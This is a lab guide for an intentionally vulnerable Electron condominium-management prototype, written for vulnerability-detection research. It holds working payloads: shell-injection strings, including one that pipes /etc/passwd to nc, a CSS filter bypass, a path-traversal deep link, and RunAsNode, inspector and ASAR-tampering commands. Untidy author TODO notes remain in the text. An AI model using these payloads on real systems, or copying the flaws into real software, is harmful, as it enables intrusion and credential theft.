# Condominium App: Vulnerability Demonstration Guide

> **Warning:** This academic prototype intentionally contains security vulnerabilities for static-analysis and vulnerability-detection research.
>
> Run all demonstrations in a disposable virtual machine or isolated lab environment. Do not use real credentials, personal data, or production documents. Do not expose the application to untrusted networks.

## 1. Overview

The application is an Electron-based condominium management prototype with administration/resident chat, document upload and archive, and polls.

The project contains the following vulnerability test cases:

| ID | Vulnerability | Main component |
|---|---|---|
| V1 | Remote content in a privileged window | `main.js`, `preload.js`, `renderer.js` |
| V2 | CSS content injection | `faultProcessor.js` |
| V3 | Data-to-sink / command injection | `main.js` |
| V4 | Custom-protocol / deep-link injection | `main.js` |
| V5 | Supply-chain compromise | Intentionally omitted |
| V6 | Missing Electron runtime hardening | `package.json` |
| V7 | Local state access (unprotected local data) | `main.js` |

## 2. V1: Remote Content in a Privileged Window

### Objective

Demonstrate that content loaded from a completely untrusted, attacker-controlled
URL ends up with the same `condoAPI` bridge and, in practice, the same
reach into the application's IPC handlers as the trusted local renderer.

Two design choices combine to cause this:

1. `chat:openLinkPreview` opens the attacker-supplied URL in a **new
   `BrowserWindow`** that is given the exact same `preload.js` as the main
   window (same `webPreferences`, same `contextBridge` surface). There is no
   trusted-host allow-list and no separate, restricted preload for
   remotely-loaded content.
2. `preload.js` exposes a generic passthrough, `invoke: (channel, ...args) =>
   ipcRenderer.invoke(channel, ...args)`, alongside the fixed-channel
   wrappers. Any content holding a reference to `window.condoAPI` can
   therefore call **any** IPC channel by name, not just the ones with a
   dedicated wrapper method.

### Why this happens

PUT THE REFERENCES WITH THIS [main.js](/src/main/main.js#L385) (FOR EXAMPLE) PLS

Most IPC handlers in `main.js` call `isTrustedSender(event)` first, which
checks that the calling frame's URL starts with `file://` and rejects it
otherwise. That would normally stop a remote page from getting anything
useful back, even through the generic `invoke()` passthrough. However,
`chat:history` and `docs:list` are defined without that check at all — they
are the only two data-returning handlers in the file that skip it. A remote
page loaded via `chat:openLinkPreview`, which is not `file://` it is http://127.0.0.1:8000/v1-test.html and is not
meant to be trusted, can still call `window.condoAPI.invoke("chat:history")`
and `window.condoAPI.invoke("docs:list")` through the generic passthrough and
get real application data back, because those two specific handlers never
checked who was asking.

### Step 1: Check the test webpage

Check the file named `v1-test.html`:

### Step 2: Start the local HTTP servers

Open a terminal in the directory containing `v1-test.html`:

```bash
python -m http.server 8000 --bind 127.0.0.1
```

Open a second terminal and run:

On Linux:
``` bash
nc -lvnp 9000
```
Or in Windows PowerShell:
```powershell
ncat -lvp 9000
```

### Step 3: Open the application

1. Start the application using `npm start`.
2. Log in using one of the demonstration profiles.
3. **Log in as the administrator account** (`admin` / `Admin-demo-2026!`)
4. Send the URL below in a chat message:

```text
http://127.0.0.1:8000/v1-test.html
```

5. Use the application's **Open in app** button or just click the link.
6. The webpage should open in a separate Electron window.

7. Observe the output on the nc/ncat listener. If the vulnerability is present, the remote page can silently invoke privileged IPC handlers in the main process.
8. Check whether both `chat:history` and `docs:list` return data to the remote page, even though the page is not part of the application and has no role or privilege.

## 3. V2: CSS Content Injection

### Objective

Demonstrate the sanitization-order problem in `sanitizeStyleValue()` inside `faultProcessor.js`.

The filter removes `url()` and `attr()` before stripping CSS comments. As a result, a CSS function name split by a comment may be reassembled after the initial filtering step.

### Why this happens

PUT THE REFERENCES WITH THIS [main.js](/src/main/main.js#L385) (FOR EXAMPLE) PLS

`sanitizeStyleValue()` runs three steps in a fixed order: (1) strip
`url()`/`attr()` calls, (2) keep only whitelisted declarations, (3) strip CSS
comments. A payload like `u/**/rl(...)` does not match the `url(...)` regex
in step 1, because the literal text `url(` does not appear yet. The
comment is still in the way. It passes step 1 untouched. Only in step 3,
after whitelisting has already approved the declaration, is the `/**/`
comment removed, which silently reassembles `u` + `rl(` into a working
`url(...)` call. Running comment-stripping *before* function-stripping would
close this gap.

### Test payload

```css
background-image: u/**/rl(http://127.0.0.1:8000/v2-test);
```

The important part is:

```css
u/**/rl(...)
```

### Step 1: Start a local HTTP server

Use the following command in a test directory:

```bash
python -m http.server 8000
```

This provides a local endpoint for observing requests.

### Step 2: Submit the CSS payload

Use the application's functionality that processes Markdown-like content through `faultProcessor.js`.

Submit the following style value:

```html
<span style="background-image:u/**/rl(http://127.0.0.1:8000/v2-test)">V2 CSS injection test</span>
```

POR CAUSA DOS CSPs NUNCA IREMOS VER A IMAGEM OU WHAT EVER QUE METEMOS AQUI POR ISSO RECOMENTDO
FAZER COM ESTE 
<span style="content:a/**/ttr(title);display:block;color:red;font-size:20px" title="CSS attr injection">V2 attr test</span>

PORQUE SE NAO TEMOS DE ABIRR AS DEVTOOLS SE QUISERMSO MATER OS 2 ENTAO INDICAR CLARAMENTE QUE TEMOS DE ABRIR AS DEVTOOLS PARA VER O RESULTADO DO URL. DO attr da para ver logo. AH NAO CALMA
A COR NAO ESTA DENTRO DO ATTR POR ISSO NAO FUNCIONA LOL BEM ANYWAY A VULNERABILIDADE NAO ESTA SO NO 
URL E NO ATTR E SIM NO CSS EM GERAL. SE QUISEREMOS TESTAR O URL TEMOS DE ABRIR AS DEVTOOLS PARA VER O REQUEST A SER FEITO PARA O SERVIDOR LOCAL. SE QUISERMOS TESTAR O ATTR PODEMOS VER LOGO NA PAGINA.

If the application only accepts CSS through a Markdown or HTML input, place the value in the corresponding supported input field.

### Step 3: Inspect the result

Check the HTML produced by `faultProcessor.js`, whether the CSS comment was removed, whether the resulting CSS contains a reconstructed `url(...)` function, and whether the browser attempts to request `/v2-test`.

### Expected result

If the sanitization-order issue is present, the comment may be removed after the function-filtering stage, leaving a reconstructed CSS function.

The local HTTP server may show a request for `/v2-test`.

## 4. V3: Data-to-Sink Injection

### Objective

Demonstrate two **independent** data-to-sink paths in `main.js` that both
build a shell command string and pass it to `exec()`. They must be tested
separately, since they are reached through different parts of the UI.

- **V3-A** — `archive:search`: the document-archive **search bar** query is
  interpolated into a `grep` command.
- **V3-B** — `chat:previewAttachment`: an attachment reference carried in a
  **chat message** is interpolated into a different `grep`-adjacent command
  (`head -c 300 ...`).

  TODO MISSING PART OF WINDOWS

### Why this happens

Both `archive:search` and `chat:previewAttachment` build their command with
plain string interpolation (`` `grep -ril "${term}" ...` ``, `` `head -c 300
"${DOCUMENTS_DIR}/${ref}"` ``) and hand the resulting string to Node's
`exec()`, which runs it through `/bin/sh -c`. Because the untrusted value is
never passed as a separate argv entry (as `execFile()` would require), shell
metacharacters inside it — `"`, `;`, `&`, `|`, `$(...)` — are interpreted by
the shell instead of being treated as literal text. `execFile()` is used
safely elsewhere in the same file (e.g. `docs:convertToText`), which is why
this is a data-to-sink bug rather than a missing-feature gap.

### V3-A: Archive search injection

#### Test payload

Enter the following directly into the document archive's **search bar**:

Linux:
```text
test"; gnome-calculator; echo "
```

Windows:
```text
test" & calc.exe & rem "
```

#### Step 1: Inspect the handler

Open `src/main/main.js` and find the `archive:search` handler. Check how the
search-bar `query` is received and how it is interpolated into the `grep`
command passed to `exec()`.

#### Step 2: Trigger the search

1. Start the application and log in.
2. Open the document archive's search functionality.
3. Enter the test payload above as the search term.

#### Step 3: Observe the result

A calculator window opening (or, on Linux, the marker text appearing
alongside the search output) is evidence that the shell interpreted the
injected syntax rather than treating it as a literal search term.

### V3-B: Chat attachment-preview injection

#### Test payload

The reference must *start with the name of a document that actually exists*
(e.g. `test.txt`, which ships in `data/documents/`), because
`scanForAttachmentPreview()` in `renderer.js` only attaches the "View
Preview" button when `ref.startsWith(filename)` for a real file. A bare
`test"; ...` payload (without a matching filename) never renders the
preview button, so the chat UI never gives you a way to trigger it.

Deliver the payload as an actual chat message, typed literally into the chat
input, so the attack chain matches the intended scenario (content injection
→ UI match → command injection):

```html
<span data-ref="fee_receipt_march_2026.txt&quot;; echo V3_TEST_MARKER; echo &quot;">fee_receipt_march_2026.txt</span>
```

For Windows:
```html
<span data-ref="fee_receipt_march_2026.txt&quot; &amp; echo V3_TEST_MARKER &amp; rem ">fee_receipt_march_2026.txt</span>
```

`toSafeChatHtml()` allows `span` with `data-ref`, and the `&quot;` entities
decode to literal `"` characters once parsed, breaking out of the handler's
`"${DOCUMENTS_DIR}/${ref}"` quoting.

#### Optional stronger variant: real exfiltration

To go beyond a marker and actually exfiltrate data, use a document that
exists and is more sensitive, and a **raw TCP listener** (not an HTTP
server, since the payload pipes to `nc`, not an HTTP client):

```text
nc -lvnp 8000
```
Or in Windows PowerShell:
```powershell
ncat -lvp 8000
```

Then send the following payload in a chat message:

```html
<span data-ref="internal_regulations.txt&quot; && cat /etc/passwd | nc 127.0.0.1 8000 #">internal_regulations.txt</span>
```

For Windows:
```html
<span data-ref="internal_regulations.txt&quot; &amp; type C:\Windows\System32\drivers\etc\hosts | ncat 127.0.0.1 8000 &amp; rem ">internal_regulations.txt</span>
```

`internal_regulations.txt` is the real filename (single underscore) seeded
by `prepareData()`; double-check it matches exactly, or the UI match fails
the same way as above.

#### Step 1: Inspect the handler

Open `src/main/main.js` and find `chat:previewAttachment`. Check how the
`data-ref` value is received, how the reference is validated, how the
command is constructed, and whether the command is passed to `exec`,
`execFile`, or another process API.

#### Step 2: Prepare a test attachment

1. Start the application and log in.
2. Confirm `test.txt` is listed in the document archive (seeded by default).
3. Send the chat message containing the payload above.

#### Step 3: Trigger the preview

Use the chat UI's attachment-preview ("View Preview") button that appears
on the message.

#### Step 4: Observe the result

Inspect the command constructed by the handler, the process output, and the
application logs.

#### Expected result

If the value is interpolated into a shell command without safe argument
handling, the shell interprets the injected syntax separately from the
intended filename. The appearance of `V3_TEST_MARKER` in the process output
is evidence that the value was interpreted as shell syntax rather than as a
literal attachment reference.

**Note:** This payload depends on the exact command string. If the handler
uses different quoting or a different shell, the syntax may need to be
adapted.

## 5. V4: Custom Protocol / Deep-Link Injection

### Objective

Demonstrate the security risks in the custom `condo://` protocol handlers.

The relevant functions are `handleDeepLink()` and `registerProtocolHandler()`.

The prototype contains two paths: `condo://open-doc/...` and `condo://search?q=...`.

### V4-A: Document path handling (path confinement)

NAO QUERO ISTO COM O V4 CANARIO QUERO ISTO COM O CONTRUCTION-WORK.BAT OU .SH PARA LINUX
!!!!!!
TODO URGENTE!!!

#### Why this happens

`handleDeepLink()` builds the destination with plain
`path.join(DOCUMENTS_DIR, filename)`, instead of reusing `resolveSafePath()`
— the helper the IPC document handlers already use, which strips directory
components with `path.basename()`. A literal `..` in the URL is **not**
enough to exploit this: Node's `URL` parser normalizes dot path segments
during parsing, so `condo://open-doc/../v4-canary.txt` is collapsed to
`/v4-canary.txt` before `handleDeepLink()` ever sees it (verified directly
with `new URL(...)`). What does survive is a **percent-encoded slash**: the
parser leaves `%2f` alone (it only normalizes literal `.` and `..`
*segments*, not the encoded separator), so `..%2fv4-canary.txt` reaches the
handler as one path segment, `..%2fv4-canary.txt`, and the handler's own
`decodeURIComponent()` call only then turns it into the literal
`../v4-canary.txt` — reconstructing the traversal the URL parser thought it
had already neutralized.

#### Test URL

```text
condo://open-doc/..%2fv4-canary.txt
```

To test path confinement without accessing real system files, create a
harmless canary file in the project root.

#### Step 1: Create a canary file

`DOCUMENTS_DIR` is `data/documents/`, one level below the project root, so a
single `../` only reaches `data/`, not the project root. Create
`v4-canary.txt` **inside `data/`** (i.e. `data/v4-canary.txt`, one level
above `data/documents/`), not in the project root:

```text
V4 PATH CONFINEMENT TEST
This file is outside the documents directory and contains no sensitive information.
```

#### Step 2: Trigger the deep link

This path is only exploitable end-to-end on Windows, because the handler
always shells out via `cmd.exe` regardless of platform:

```powershell
npx electron . "condo://open-doc/..%2fv4-canary.txt"
```

On Linux/macOS, `cmd.exe` will not be found, so the process-execution part
cannot be observed directly — but the path-confinement failure itself can
still be confirmed by instrumenting or logging the `destination` variable
inside `handleDeepLink()` before the `execFile()` call, to see that it
resolves outside `DOCUMENTS_DIR`.

#### Step 3: Observe the result

Check whether the application rejects the path, resolves it within the
documents directory, or opens the canary file outside the documents
directory.

#### Expected result

If the handler joins the decoded path to the documents directory without
applying the safe-path validation used elsewhere, the canary file is opened
despite being outside the intended directory. This demonstrates a
path-confinement failure, independent of whatever `execFile()` does with the
result.

### V4-B: Search parameter handling

#### Objective

Check whether the `q` parameter is interpolated into a shell command.

#### Why this happens

Same root cause as V3-A/V3-B: the query string is concatenated into a
`grep` command string passed to `exec()`. The difference here is the entry
point — this one is reachable through an OS-level `condo://` URL rather
than through the application's own UI, so it does not require the attacker
to go through chat, login, or any other in-app boundary. Any locally
installed program, or a webpage the user's browser is told to open via this
protocol, can trigger it.

#### Step 1: Inspect the handler

Find the `condo://search` handling code in `main.js`. Check how the query
parameter is decoded, how the search command is constructed, whether the
command uses a shell, and whether the query is passed as a separate
argument or interpolated into a command string.

#### Step 2: Prepare a test URL

The following URL contains a shell-syntax marker:

```text
condo://search?q=test%3B%20echo%20V4_TEST_MARKER
```

Decoded query:

```text
test; echo V4_TEST_MARKER
```

Alternatively, to get a more visible effect, use a platform-appropriate
calculator payload (pick one):

Linux:
```text
condo://search?q=test%3B%20gnome-calculator
```

Windows:
```text
condo://search?q=test%22%20%26%20calc.exe%20%26%20rem%20%22
```

#### Step 3: Trigger the URL

```bash
npx electron . "condo://search?q=test%3B%20echo%20V4_TEST_MARKER"
```
Or for Windows:
```powershell
npx electron . "condo://search?q=test%22%20%26%20calc.exe%20%26%20rem%20%22"
```

Or, once the app is already running and protocol registration is
configured, use the operating system's protocol handling, for example on
Linux:

```bash
xdg-open 'condo://search?q=test%3B%20echo%20V4_TEST_MARKER'
```

Behaviour can differ between a development run and a packaged build.

#### Step 4: Observe the result

Inspect the application's logs and the process output.

#### Expected result

If the query is interpolated into a shell command without safe argument
handling, the shell interprets the injected syntax. The appearance of
`V4_TEST_MARKER` in the relevant process output is evidence of command
interpretation.

**Important:** This test depends on the actual command construction. If the
handler does not use a shell, or quotes the query safely, this payload
should not execute.

## 6. V5: Intentionally Out of Scope

V5 is intentionally omitted.

A convincing supply-chain compromise would require a compromised dependency or a deliberately malicious package lifecycle script. That is outside the intended scope of this prototype.

No malicious dependency or lifecycle script should be introduced for this demonstration.

## 7. V6: Missing Electron Runtime Hardening

### Objective

Assess whether the packaged Electron application has the expected runtime protections.

This vulnerability is not demonstrated through a user-input payload. It must be assessed against an actual packaged build.

### Why this happens

`package.json`'s `build` section has no `electronFuses` key at all. Without
it, electron-builder leaves every Electron Fuse at its upstream default,
which means `RunAsNode` and `EnableNodeCliInspectArguments` both ship
**enabled**, and the pair of fuses needed for ASAR integrity verification
(`OnlyLoadAppFromAsar` + `EnableEmbeddedAsarIntegrityValidation`) ships
**disabled**. None of this requires crafting an input; it is a packaging
configuration gap, visible directly in `package.json` and confirmed against
the built binary with the official `@electron/fuses` CLI.

### Step 1: Inspect package.json

Open `package.json` and find the `build` section.

Check whether Electron Fuses are configured.

The relevant protections include `RunAsNode` and `EnableNodeCliInspectArguments`.

Also check whether the packaged application has an archive-integrity verification mechanism configured.

```bash
grep -RniE "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity" package.json
```
Or for Windows PowerShell:
```powershell
Select-String -Path package.json -Pattern "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity" -AllMatches
```

### Step 2: Create a packaged build

Run:

```bash
npm run package
```

The configured output depends on the operating system and the `electron-builder` targets.

### Step 3: Assess the packaged application

`npm run package` produces `dist/linux-unpacked/` (the unpacked app, fastest
to inspect) and `dist/CondoApp-0.1.0.AppImage` (the distributable). Use
`dist/linux-unpacked/` directly — no need to extract the AppImage unless you
specifically want to test the distributable artifact.

#### Step 3.1: Find the executable

```bash
ls dist/linux-unpacked/
```

For Windows, the unpacked directory is `dist/win-unpacked/` and the executable is `CondoApp.exe`:
```bash
ls dist/win-unpacked/
```

electron-builder names the executable after `build.productName`
(`CondoApp` in `package.json`), so look for `dist/linux-unpacked/condominium-app`
or `dist/linux-unpacked/CondoApp` — the exact casing depends on the
electron-builder version; `ls` will show you which one exists.

#### Step 3.2: Read the Fuses with the official tool

Electron Fuses are bits burned into the Electron binary at package time; you
read them with the `@electron/fuses` CLI (no need to add it as a project
dependency, `npx` fetches it on demand):

```bash
npx @electron/fuses read --app dist/linux-unpacked/condominium-app
```

```bash
npx @electron/fuses read --app dist/win-unpacked/CondoApp.exe
```

This prints every fuse and its state (`Enabled`/`Disabled`), including
`RunAsNode` and `EnableNodeCliInspectArguments`. Because `package.json` has no
`build.electronFuses` key at all, expect both to still be at Electron's
built-in default (enabled), which is the vulnerability: a hardened package
should explicitly disable both.

#### Step 3.3: Prove `RunAsNode` is actually exploitable

If the reader shows `RunAsNode: Enabled`, demonstrate the impact directly —
this turns the packaged app into an arbitrary Node.js interpreter, a full
Local-adversary code-execution primitive that bypasses the application
entirely:

```bash
ELECTRON_RUN_AS_NODE=1 dist/linux-unpacked/condominium-app -e "console.log(require('os').userInfo())"
```

```powershell
$env:ELECTRON_RUN_AS_NODE = "1"
.\dist\win-unpacked\CondoApp.exe -e "console.log(require('os').userInfo())"
```

If this prints the OS user info instead of launching the GUI, the fuse is
live and exploitable.

#### Step 3.4: Prove `EnableNodeCliInspectArguments` is actually exploitable

For Linux:
```bash
dist/linux-unpacked/condominium-app --inspect=9229 &
sleep 2
curl -s http://127.0.0.1:9229/json/version
kill %1
```

For Windows PowerShell:
```powershell
$proc = Start-Process -FilePath "dist\win-unpacked\CondoApp.exe" -ArgumentList "--inspect=9229" -PassThru -NoNewWindow
Start-Sleep -Seconds 3
curl.exe -s http://127.0.0.1:9229/json/version
taskkill /IM CondoApp.exe /F
```

A JSON response (rather than a connection error) means the flag was honored
and a debugger can attach to the running app's Node context — including the
main process, i.e. full Node.js access.

#### Step 3.5: Check archive-integrity enforcement

Electron's embedded ASAR-integrity check requires two fuses together
(`OnlyLoadAppFromAsar` and `EnableEmbeddedAsarIntegrityValidation`) *and*
electron-builder computing and embedding the header hash at build time.
Without `electronFuses` configured, neither is set, so you can tamper with
the packaged code and it will still run unmodified:

```bash
npx asar extract dist/linux-unpacked/resources/app.asar /tmp/extracted
echo "console.log('TAMPERED BUILD RAN');" >> /tmp/extracted/src/main/main.js
npx asar pack /tmp/extracted dist/linux-unpacked/resources/app.asar
dist/linux-unpacked/condominium-app
```

For Windows:

```powershell
npx asar extract dist/win-unpacked/resources/app.asar "$env:TEMP\extracted"
Add-Content "$env:TEMP\extracted\src\main\main.js" "console.log('TAMPERED BUILD RAN');"
npx asar pack "$env:TEMP\extracted" dist/win-unpacked/resources/app.asar
.\dist\win-unpacked\CondoApp.exe
```

If the app starts normally and you see `TAMPERED BUILD RAN` in the terminal,
there is no integrity verification: an attacker with local write access to
the installed app (V6/local adversary) can modify it silently.

### Expected result

If the packaged application leaves these protections enabled or does not apply the expected integrity protections, document the missing hardening.

**Important:** `npm start` is not sufficient evidence for this vulnerability. The assessment must use the packaged application.

## 8. V7: Local State Access (Unprotected Local Data)

### Objective

Demonstrate that the application protects one piece of local state correctly
(the remembered session, via `safeStorage` + `chmod 0600`) but leaves other
locally persisted data completely unprotected — plain text, default file
permissions, in the same `userData` directory. A Local adversary (unprivileged
code or another OS account able to read the current user's files, which on a
typical single-user desktop is just "any other process running as that
user") does not need to touch the app's UI or IPC surface at all; reading the
files is enough.

Two independent instances are seeded in `main.js`:

### V7-A: Plaintext credential log

#### Why this happens

`logAuthAttempt()` writes every login attempt with `fs.appendFileSync()`,
which creates the file with the OS default permissions and never calls
`fs.chmodSync()`. This is inconsistent with `writeEncryptedSession()` a few
lines above it in the same file, which both encrypts its content with
`safeStorage` *and* explicitly sets `0o600`. The credential log is framed in
the code comments as leftover "support" diagnostic logging, but it records
the literal plaintext password typed into the login form for every attempt,
successful or not.

#### Step 1: Find `userData`

Electron's `userData` path depends on the OS and `appId`/`productName`; for a
dev run (`npm start`) it is typically:

- Linux: `~/.config/condominium-app/`
- macOS: `~/Library/Application Support/condominium-app/`
- Windows: `\AppData\Roaming\condominium-app\`

#### Step 2: Trigger some login attempts

1. `npm start`
2. Try logging in with a deliberately wrong password once.
3. Log in successfully as `resident`.

#### Step 3: Read the log as the Local adversary would

```bash
cat ~/.config/condominium-app/auth-debug.log
```

```powershell
Get-Content C:\Users\User\AppData\Roaming\condominium-app\auth-debug.log
```

#### Expected result

The file contains both attempts in plain text, including the literal
password typed into the form, e.g.:

```text
2026-...Z user="resident" password="wrong-one" success=false
2026-...Z user="resident" password="Resident-demo-2026!" success=true
```

No decryption, no privilege escalation, and no interaction with the running
app is needed to read this — any local process with normal filesystem access
to the user's profile can recover every credential ever typed.

### V7-B: Vote-anonymity break via plaintext poll persistence

#### Why this happens

Casting a vote implies an expectation of secrecy, but `poll:cast-vote` keeps
`poll.votes[name] = option` and `persistPolls()` writes that exact mapping
to `polls.json` with `fs.writeFileSync()` — plain JSON, no encryption, no
`chmod`. The data model itself is the problem here, not a missing access
check: nothing in the IPC surface or UI needs to be bypassed, because the
confidential link between identity and vote is simply written to disk in
the open.

#### Step 1: Create a poll and vote

1. Log in as `admin`, create a poll (e.g. "Approve the new elevator?").
2. Log out, log in as `resident`, cast a vote.

#### Step 2: Read the file as the Local adversary

```bash
cat ~/.config/condominium-app/polls.json
```
Or for Windows PowerShell:
```powershell
Get-Content C:\Users\User\AppData\Roaming\condominium-app\polls.json
```

#### Expected result

```json
[
  {
    "id": 1,
    "title": "Approve the new elevator?",
    "options": ["Yes", "No"],
    "votes": { "João Pereira (Unit 3B)": "Yes" }
  }
]
```

The resident's real name is mapped directly to their vote. This is not a
privilege-escalation bug — no authorization was bypassed and no new
capability was gained — but it is squarely a V7 instance: confidential local
state (here, something the application's own domain model implies should be
anonymous) is stored without any protection, and a Local adversary recovers
it without ever going through the app.

## Scope and safety

These vulnerabilities are intentional test cases, not recommended
implementation patterns. Run the application only in a disposable virtual
machine or another isolated test environment. Do not use real personal data,
credentials, or documents.